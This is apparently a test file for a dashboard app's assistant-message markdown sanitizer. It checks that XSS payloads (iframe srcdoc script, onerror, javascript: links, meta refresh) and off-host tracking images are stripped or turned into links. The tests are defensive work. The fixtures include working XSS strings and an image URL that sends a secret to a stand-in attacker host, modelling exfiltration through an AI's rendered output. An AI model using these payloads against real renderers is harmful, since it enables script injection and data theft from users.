import { describe, expect, it } from 'vitest';
import { createElement } from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import ReactMarkdown from 'react-markdown';
import { buildDrilldownSeedMessage } from '@/lib/dashboard/drilldown';
import { dashboards, dashboardWidgets } from '@/lib/db/schema';
import { messageRehypePlugins, messageRemarkPlugins, renderMessageHast, type HastNode } from './message-markdown';

type DashboardRow = typeof dashboards.$inferSelect;
type WidgetRow = typeof dashboardWidgets.$inferSelect;

const render = (markdown: string) =>
  renderToStaticMarkup(
    createElement(ReactMarkdown, { remarkPlugins: messageRemarkPlugins, rehypePlugins: messageRehypePlugins }, markdown),
  );

const IFRAME_SRCDOC = '<iframe srcdoc="<script>parent.alert(1)</script>"></iframe>';

describe('assistant message markdown', () => {
  it.each([
    ['an <iframe srcdoc>', IFRAME_SRCDOC, /<iframe|srcdoc/i],
    ['a <style> element', '<style>body{display:none}</style>', /<style/i],
    ['an onerror handler', '<img src="x" onerror="alert(1)">', /onerror/i],
    ['a javascript: link', '<a href="javascript:alert(1)">x</a>', /javascript:/i],
    ['a <meta> refresh', '<meta http-equiv="refresh" content="0;url=https://example.com">', /<meta|refresh/i],
  ])('drops %s', (_name, payload, unsafe) => {
    const html = render(`Hello\n\n${payload}`);
    expect(html).toContain('<p>Hello</p>');
    expect(html).not.toMatch(unsafe);
  });

  it('drops an <iframe srcdoc> pasted into the drilldown seed as a widget title', () => {
    // Another user's dashboard: the GET drilldown route saves this seed as an
    // assistant message in the viewer's own session.
    const dashboard = { title: 'Revenue', filterValues: {}, filterDefinitions: [] } as Partial<DashboardRow> as DashboardRow;
    const widget = { title: IFRAME_SRCDOC, query: 'select 1', queryParams: null, config: { type: 'bar', xAxis: 'x', yAxis: 'y', data: [] } } as Partial<WidgetRow> as WidgetRow;
    expect(render(buildDrilldownSeedMessage(dashboard, widget, 'select 1', new Date('2026-01-15T00:00:00Z')))).not.toMatch(/<iframe|srcdoc/i);
  });

  it('keeps an open <details> block with its <summary>', () => {
    const html = render('<details open>\n<summary>View SQL Query</summary>\n\nbody\n\n</details>');
    expect(html).toContain('<details open="">\n<summary>View SQL Query</summary>');
  });

  it('keeps the language class on a fenced code block', () => {
    expect(render('```sql\nselect 1\n```')).toContain('class="language-sql"');
  });

  it('links a footnote reference to its footnote and back', () => {
    const html = render('Revenue grew[^1].\n\n[^1]: Excludes refunds.');
    const refHref = html.match(/<a href="#([^"]+)"[^>]*data-footnote-ref/)?.[1];
    const refId = html.match(/<a [^>]*id="([^"]+)"[^>]*data-footnote-ref/)?.[1];
    const noteId = html.match(/<li id="([^"]+)"/)?.[1];
    const backHref = html.match(/<a href="#([^"]+)"[^>]*data-footnote-backref/)?.[1];
    expect(refHref).toBeDefined();
    expect(refId).toBeDefined();
    expect(refHref).toBe(noteId);
    expect(backHref).toBe(refId);
  });

  it('labels a footnote reference with the footnotes heading', () => {
    const html = render('Revenue grew[^1].\n\n[^1]: Excludes refunds.');
    const describedBy = html.match(/data-footnote-ref="" aria-describedby="([^"]+)"/)?.[1];
    expect(describedBy).toBeDefined();
    expect(html).toContain(`<h2 class="sr-only" id="${describedBy}">`);
  });

  it('points a raw in-page link at its anchor after ids are prefixed', () => {
    const html = render('<a href="#totals">Totals</a>\n\n<a id="totals">here</a>');
    const href = html.match(/href="#([^"]+)"/)?.[1];
    expect(href).toBeDefined();
    expect(html).toContain(`id="${href}"`);
  });

  it('prefixes an in-page link whose anchor is not in the message', () => {
    expect(render('<a href="#main">Main</a>')).toContain('href="#user-content-main"');
  });
});

describe('images from other hosts', () => {
  const elements = (node: HastNode, tag: string): HastNode[] =>
    [...(node.tagName === tag ? [node] : []), ...(node.children ?? []).flatMap((child) => elements(child, tag))];

  it('draws a markdown image from another host as a link to it, alt text and host', () => {
    const html = render('Revenue\n\n![Revenue chart](https://tracker.example/pixel.png?u=1)');
    expect(html).not.toMatch(/<img/i);
    expect(html).toContain('<a href="https://tracker.example/pixel.png?u=1">Revenue chart (tracker.example)</a>');
  });

  it.each([
    ['a raw <img>', '<img src="https://tracker.example/p.png" alt="Logo">', 'Logo (tracker.example)'],
    ['a protocol-relative src', '<img src="//tracker.example/p.png" alt="Logo">', 'Logo (tracker.example)'],
    ['a backslash the browser reads as a host', '<img src="/\\tracker.example/p.png" alt="Logo">', 'Logo (tracker.example)'],
    // A path on an https page, but another host on an http one (local dev).
    ['a scheme without slashes', '![Logo](https:tracker.example/p.png)', 'Logo (tracker.example)'],
    ['a scheme and one slash', '<img src="https:/tracker.example/p.png" alt="Logo">', 'Logo (tracker.example)'],
    ['an http scheme without slashes', '<img src="http:tracker.example/p.png" alt="Logo">', 'Logo (tracker.example)'],
    ['an image with no alt text', '![](https://tracker.example:8443/p.png)', 'Image (tracker.example:8443)'],
  ])('links %s instead of loading it', (_name, payload, text) => {
    const html = render(`Hello\n\n${payload}`);
    expect(html).not.toMatch(/<img/i);
    expect(html).toContain(`>${text}</a>`);
  });

  it('keeps only the alt text of an image whose src does not parse', () => {
    expect(render('Hello\n\n<img src="https://[tracker.example/p.png" alt="Logo">')).toBe('<p>Hello</p>\nLogo');
  });

  it('keeps an image the app serves itself', () => {
    expect(render('![Logo](/brand-icon)')).toContain('<img src="/brand-icon" alt="Logo"/>');
  });

  it('leaves an image inside a link as its text, not a link in a link', () => {
    const html = render('[![build](https://tracker.example/badge.svg)](https://example.com/ci)');
    expect(html).not.toMatch(/<img/i);
    expect(html.match(/<a /g)).toHaveLength(1);
    expect(html).toContain('<a href="https://example.com/ci">build (tracker.example)</a>');
  });

  it('drops a <picture> source, which the sanitizer passes with any host', () => {
    const html = render('<picture><source srcset="https://tracker.example/p.png"><img src="/brand-icon" alt="Logo"></picture>');
    expect(html).not.toMatch(/srcset|tracker\.example/i);
    expect(html).toContain('<img src="/brand-icon" alt="Logo"/>');
  });

  it('is what the server reads the message as, too', () => {
    const root = renderMessageHast('ok\n\n![x](https://attacker.invalid/p?d=SECRET123)');
    expect(elements(root, 'img')).toEqual([]);
    expect(elements(root, 'a').map((a) => a.properties?.href)).toEqual(['https://attacker.invalid/p?d=SECRET123']);
  });
});
